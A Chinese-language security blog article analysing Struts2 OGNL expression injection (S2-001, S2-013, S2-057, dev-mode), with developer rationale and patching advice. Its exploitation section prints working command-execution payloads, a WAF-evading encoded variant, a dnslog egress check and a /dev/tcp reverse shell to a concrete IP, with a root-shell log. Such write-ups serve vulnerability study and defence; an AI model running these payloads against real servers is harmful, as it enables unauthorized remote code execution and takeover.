---
layout: about
category: about
Researchname: Struts2Deser
author: Bin4xin
wrench: 2026-12-08
permalink: /about/Struts2Deser/
toc: true
desc: 「反序列化」
---
# Struts2 Deser

**写在文前：**

本文是对 `Struts2` 框架**表达式注入 / 反序列化**这条攻击线的系统梳理。

第一小结是**框架视角**：Struts2 的历史、核心组件与使用场景；
第二小结是**代码视角**：Java 反序列化的调用帧，以及 Struts2 中真实的 OGNL 求值点；
第三小结是**开发视角**：框架作者为什么要这么写，以及开发者该怎么修；
第四小结是**实战视角**：从表达式计算注入到最终拿到 Shell。

**——致勤奋的所有人**

{: .table}
| 不一样的STRUTS2框架浅析思路梳理 |
| :--- | :--- | :--- |
| STRUTS2框架简介以及相关用途 | 反序列化分析 | 为什么写这样的代码 | 反序列化实战 |
| ✅简介：关于STRUTS2的历史和相关实现组件 | ✅ JAVA代码反序列化FRAMES | ❎开发者写这样代码的用意 | ✅利用表达式计算注入执行代码 |
| ✅用途：STRUTS2框架的使用场景和解决痛点 | ✅ [调试环境部署](/about/Dynamic-analysis-of-java-framework-code/) | ❎开发者如何修复 | ✅最终目标：GETSHELL |

---

本文初次记于 2020/05/26（原始 POC 记录见 [「Struts2」:Apache-Struts2框架漏洞复现](https://bin4xin.github.io/blog/2020/structs-2-vuln-poc/)）；
一次修改于 2026/12/08：

* 将原本只有提纲的内容补全为完整文章；
* 补齐 S2-001 / S2-013 / S2-057 / dev-mode 四类 OGNL 求值点的分析与 POC；
* 补充「开发者视角」与修复建议。

# 零：Struts2 框架的简介和相关用途

### 0x01：简介

> Apache Struts 2 是一个**开源的 MVC Web 应用框架**，
> 它以「约定优于配置」的方式简化 Java Web 应用的开发，
> 并通过插件化的拦截器（Interceptor）机制提供可扩展的能力。

历史脉络：

| 阶段 | 说明 |
| :--- | :--- |
| Struts 1（2000） | 基于 Servlet 的 MVC 框架，需要大量 `ActionForm` / `Action` / `struts-config.xml` 配置 |
| XWork（2003） | 由odge（当时独立开发）基于 **Java** 重写的 MVC 框架，Struts 2 的内核 |
| Struts 2（2007） | Apache 合并 Struts 1 与 XWork 的产物，**XWork 血统**贯穿始终 |

**Struts2 的核心组件与请求流转：**

```
HTTP 请求
   ↓
Filter（StrutsPrepareAndExecuteFilter / PrepareActionFilter）
   ↓  创建 ActionContext，初始化 ValueStack
Dispatcher（org.apache.struts2.dispatcher.Dispatcher）
   ↓  解析请求 → 定位 Action
Interceptor 链（按 struts.xml 顺序）
   ↓  ← OGNL 求值主要发生在这里
Action（业务方法）
   ↓
Result（跳转到 jsp / freemarker / velocity）
```

其中几个**必须记住**的名字：

- **`ValueStack`**（值栈）：Struts2 用来在 Action 与页面之间传递数据的核心结构，
  页面上的 `<s:property value="..."/>` 就是从栈顶开始逐层查找的。
- **`OGNL`**（Object Graph Navigation Language）：Struts2 全家桶的表达式引擎。
  **参数名、值、配置项都能被当作 OGNL 表达式求值**——这是后面所有漏洞的根源。
- **`ActionContext`**：一次请求的上下文容器，`#context` 指向它，
  攻击者常用它拿到 `HttpServletResponse` 把命令输出回显。

### 0x02：用途

Struts2 解决的痛点主要有三个：

1. **配置冗余**：Struts 1 要为每个 Action 写一遍配置；Struts2 用「约定优于配置」，
   `HelloAction` 类默认映射到 `hello` 动作，`execute()` 默认是入口方法。
2. **页面与后端的数据耦合**：ValueStack 让页面取值不依赖 `request.getAttribute`，
   减少样板代码。
3. **能力扩展困难**：Interceptor + Plugin 机制允许把「权限校验」「日志」这类横切逻辑
   以插件形式接入多个项目。

所以在**存量系统**里，Struts2 的占有率一直不低；
而在漏洞挖掘中，只要看到 `struts2` 的特征（`/login.action`、`struts2.jar`、`JSESSIONID` + `Struts2` 标记），
就应当立刻把 OGNL 求值点纳入排查范围。

---

# 一：Struts2 表达式注入 / 反序列化分析

### 1x01：Java 代码反序列化 FRAMES

先建立最基础的认识。Java 反序列化的调用帧其实非常固定：

```
ObjectInputStream.readObject()
   ↓  （反射）
目标类.readObject()
   ↓  （触发 getter / 延迟计算）
Gadget A → Gadget B → Gadget C → …
   ↓
Runtime.exec("cmd")     ← 命令执行
```

框架本身通常**没有漏洞**；出问题的是「反序列化时把数据交给了谁」。
Struts2 的特殊性在于：**它的求值入口不是 `readObject`，而是 OGNL 表达式求值**——
一旦用户输入能被当成 OGNL 表达式求值，就等价于「在服务器上执行任意 Java 代码」，
比 gadget 链更直接。

> 参考：[Java 反序列化基础](/about/javaDeser/)、
> [JRMP-Gadget 分析](/about/JRMP-Gadget/)、
> [Struts2Deser](/about/Struts2Deser/)

### 1x02：调试环境部署

光看代码不够，必须动起来。部署步骤：

1. **准备环境**：JDK 8（Struts2 低版本在 JDK 11+ 上兼容性差）、IDEA、Maven 3.x+。
2. **拉源码**：把 `struts2-core` 的源码拉下来作为依赖引入，方便直接下断点。
3. **建工程**：新建 `SpringBoot + Struts2` 工程，配置 `struts.xml`。
4. **下断点**：在 `OgnlUtil`、`ValueStack.findValue`、`TextParseUtil` 等求值入口下断点。
5. **触发**：发送带表达式的请求，观察 `ValueStack` 里的值与求值过程。

> 完整的 IDEA 断点调试方法见：[Java 框架代码动态调试分析](/about/Dynamic-analysis-of-java-framework-code/)。

### 1x03：OGNL 求值点梳理

Struts2 历史上被反复利用的求值点，大致分四类：

| 类型 | 代表 | 求值点 | 影响版本 |
| :--- | :--- | :--- | :--- |
| 错误回填 | **S2-001** | 表单校验失败后，后端把用户输入用 `%{value}` 解析后回填 | Struts 2.0.0 – 2.0.8 |
| 参数求值 | **S2-013** | `?url=` 参数被强制 OGNL 求值 | Struts 2.1 – 2.3.1 |
| 路径拼接 | **S2-057** | 访问路径中的 `${(111+111)}` 被算作 action 名 | ≤ 2.3.34、2.5.16 |
| 调试模式 | **dev-mode** | `debug=command&expression=...` 直接执行 OGNL | 开启 `struts.devMode` 时 |

**S2-001 的根因**是：用户提交表单数据并且**验证失败**时，后端会把用户之前提交的参数值
使用 `OGNL 表达式 %{value}` 进行解析，然后重新填充到对应的表单数据中。
例如注册或登录页面，提交失败后端一般会默认返回之前提交的数据，
由于后端使用 `%{value}` 对提交的数据执行了一次 OGNL 表达式解析，
所以可以直接构造 Payload 进行命令执行。

```java
// 伪代码：错误回填时走了 OGNL 求值
String value = request.getParameter("username");
TextParseUtil.translateVariables(value, stack);   // ← 求值点
```

**S2-057 的根因**是：namespace（路径）被拼接进 action 查找逻辑时，
其中的 `${...}` 被当成 OGNL 表达式计算。请求 `/$%7B(111+111)%7D/actionChain1.action`，
服务器会把 `${(111+111)}` 算成 `222`，然后去查找 `222` 这个 action，
找不到就按「未匹配到 action」的分支 302 跳转到 `/222/register2.action`——
**回显的 Location 头就是求值结果**，可以用它做无回显探测。

---

# 二：为什么写这样的代码

### 2x01：开发者写这样代码的用意

理解「为什么」比记住 payload 更重要。这些设计在当年都是合理的：

- **错误回填用 OGNL**（S2-001）：开发者希望「回填给用户看的值」和「实际的值」保持一致，
  于是在回填前做一次变量翻译。**意图是体验，代价是把用户输入送进了表达式引擎。**
- **`url` 参数强制求值**（S2-013）：框架需要一个「跳转到指定页面」的能力，
  用 OGNL 表达式来描述目标最灵活。**意图是灵活，代价是参数完全可控。**
- **路径拼接参与 action 匹配**（S2-057）：支持 `/namespace/action` 的通配匹配很方便，
  于是路径也进了求值流程。**意图是通配，代价是路径进了求值流程。**
- **dev-mode 暴露 OGNL 控制台**：开发期要能直接试表达式，调试效率高。
  **意图是调试，代价是生产环境一旦忘记关就成了后门。**

### 2x02：开发者如何修复

按优先级排列：

1. **升级版本**（根本解法）
   - S2-001 → 升级到 2.0.9 以上；
   - S2-013 → 升级到 2.3.1.2 以上；
   - S2-057 → 升级到 2.5.17 / 2.3.35 以上。
   - Struts2 历史上 CVE 极多，**不要自己判断，直接升到最新稳定版**。
2. **关闭 dev mode**：生产环境必须 `struts.devMode=false`，
   并确认 `struts.xml` 里没有 `devMode` 相关的调试 Action。
3. **不要在回填/跳转逻辑里对用户输入做 OGNL 求值**：
   需要变量替换就用纯文本替换或白名单模板；确实要支持表达式，就先做语法白名单校验。
4. **加强输入校验**：对参数名、路径段做字符白名单（禁止 `{`、`}`、`$`、`%`、`#`）。
5. **收紧 OGNL 沙箱**：使用 `OgnlUtil` 的安全限制、禁用静态方法访问
   （`allowStaticMethodAccess=false`）、启用 `SecurityManager` 限制反射。

---

# 三：反序列化实战

### 3x01：利用表达式计算注入执行代码

以 S2-001 为例。构造一个 OGNL 表达式，用 `ProcessBuilder` 起命令，
再从 `#context` 里拿到 `HttpServletResponse` 把输出打回页面：

```bash
%25{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{"whoami"})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),#f.getWriter().println(new java.lang.String(#e)),#f.getWriter().flush(),#f.getWriter().close()}
```

拆解一下这段 payload：

| 片段 | 作用 |
| :--- | :--- |
| `#a=(new java.lang.ProcessBuilder(...)).redirectErrorStream(true).start()` | 起一个 `whoami` 进程，标准错误合并到标准输出 |
| `#b=#a.getInputStream()` → `#c` → `#d` → `#e` | 把进程输出流包装成字符流并读进 `char[50000]` |
| `#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse")` | 从上下文里取响应对象 |
| `#f.getWriter().println(...)` | 把命令输出回显到页面 |

URL 编码后提交（编码后更稳妥，可以绕过一些只看明文的 WAF）：

```bash
%25%7B%23a%3D%28new+java.lang.ProcessBuilder%28new+java.lang.String%5B%5D%7B%22whoami%22%7D%29%29.redirectErrorStream%28true%29.start%28%29%2C%23b%3D%23a.getInputStream%28%29%2C%23c%3Dnew+java.io.InputStreamReader%28%23b%29%2C%23d%3Dnew+java.io.BufferedReader%28%23c%29%2C%23e%3Dnew+char%5B50000%5D%2C%23d.read%28%23e%29%2C%23f%3D%23context.get%28%22com.opensymphony.xwork2.dispatcher.HttpServletResponse%22%29%2C%23f.getWriter%28%29.println%28new+java.lang.String%28%23e%29%29%2C%23f.getWriter%28%29.flush%28%29%2C%23f.getWriter%28%29.close%28%29%7D
```

发送后回包如下，payload 中注入的命令 `whoami` 下方页面显示回显 `root`，**执行成功**：

```html
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN" "http://www.w3.org/TR/html4/loose.dtd">
<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<title>S2-001</title>
</head>
<body>
<h2>S2-001 Demo</h2>
<p>link: <a href="https://struts.apache.org/docs/s2-001.html">https://struts.apache.org/docs/s2-001.html</a></p>

<form id="login" name="login" onsubmit="return true;" action="/login.action" method="post">
<table class="wwFormTable">
	<tr>
    <td class="tdLabel"><label for="login_username" class="label">username:</label></td>
    <td
><input type="text" name="username" value="asdadas" id="login_username"/>
</td>
    </tr>
    root
```

### 3x02：S2-057 无回显探测

没有回显环境时，用路径拼接类漏洞做探测——**看响应头的 Location 就能判断表达式有没有被计算**：

```bash
GET /$%7B(111+111)%7D/actionChain1.action HTTP/1.1
Host: vuln_s2_ip:8080
DNT: 1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.61 Safari/537.36 Edg/83.0.478.37
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/ap
ng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Cookie: JSESSIONID=6567848243F5C10BA42DA6C8222FFC32
Connection: close
```

响应包：

```http
HTTP/1.1 302
Location: /222/register2.action
Content-Length: 0
Date: Wed, 27 May 2020 06:21:06 GMT
Connection: close
```

我们看到 `${(111+111)}` 表达式已经被计算——**`111+111` 的结果 `222` 出现在了 Location 头里**。
这就是最理想的探测信号：不用执行任何命令，仅凭状态码与跳转路径即可确认漏洞存在。

### 3x03：最终目标：GETSHELL

确认可以求值之后，把 `whoami` 换成反弹 shell 即可。
Payload 2（`ping dnslog.cn` 验证出网）：

```bash
%25{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{"ping","dnslog.cn"})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),#f.getWriter().println(new java.lang.String(#e)),#f.getWriter().flush(),#f.getWriter().close()}
```

Payload 3（`/dev/tcp` 反弹 shell）：

```bash
%25{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{"/bin/bash","-c","/bin/bash -i >& /dev/tcp/47.52.233.92/12341 0>& 1"})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),#f.getWriter().println(new java.lang.String(#e)),#f.getWriter().flush(),#f.getWriter().close()}
```

攻击机监听：

```bash
nc -lvnp 12341
Listening on 0.0.0.0 12341
Connection received on 120.242.209.224 17321
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
root@9485ca31e963:/usr/local/tomcat# id
uid=0(root) gid=0(root) groups=0(root)
```

拿到 root shell。

### 3x04：总结

1. **先认框架**：看到 `.action` 结尾的路径、`struts2.jar`、`Struts2` 标记，立刻进入 OGNL 视角。
2. **再定版本**：版本决定了走哪条求值点（S2-001 / S2-013 / S2-057 / dev-mode）。
3. **先探测再打**：`${(111+111)}` 这类**无副作用的算术表达式**是最安全的探测方式 ——
   它只会体现在 `Location` 头里，不会执行任何命令。
4. **执行与回显分离**：能用响应头判断就别急着执行命令；
   确认存在后再换成反弹 shell。
5. **防守方要做的事**：升级 Struts2、关闭 dev mode、给输入加字符白名单、限制 OGNL 静态方法访问。

---

## 参考

- [Apache Struts 官方安全公告](https://struts.apache.org/security/)（{:target="_blank"}）
- [S2-001 官方说明](https://struts.apache.org/docs/s2-001.html)（{:target="_blank"}）
- [Java 框架代码动态调试分析](/about/Dynamic-analysis-of-java-framework-code/)（{:target="_blank"}）
- [Java 反序列化基础](/about/javaDeser/)（{:target="_blank"}）
- [原始 POC 记录：Apache-Struts2框架漏洞复现](https://bin4xin.github.io/blog/2020/structs-2-vuln-poc/)（{:target="_blank"}）
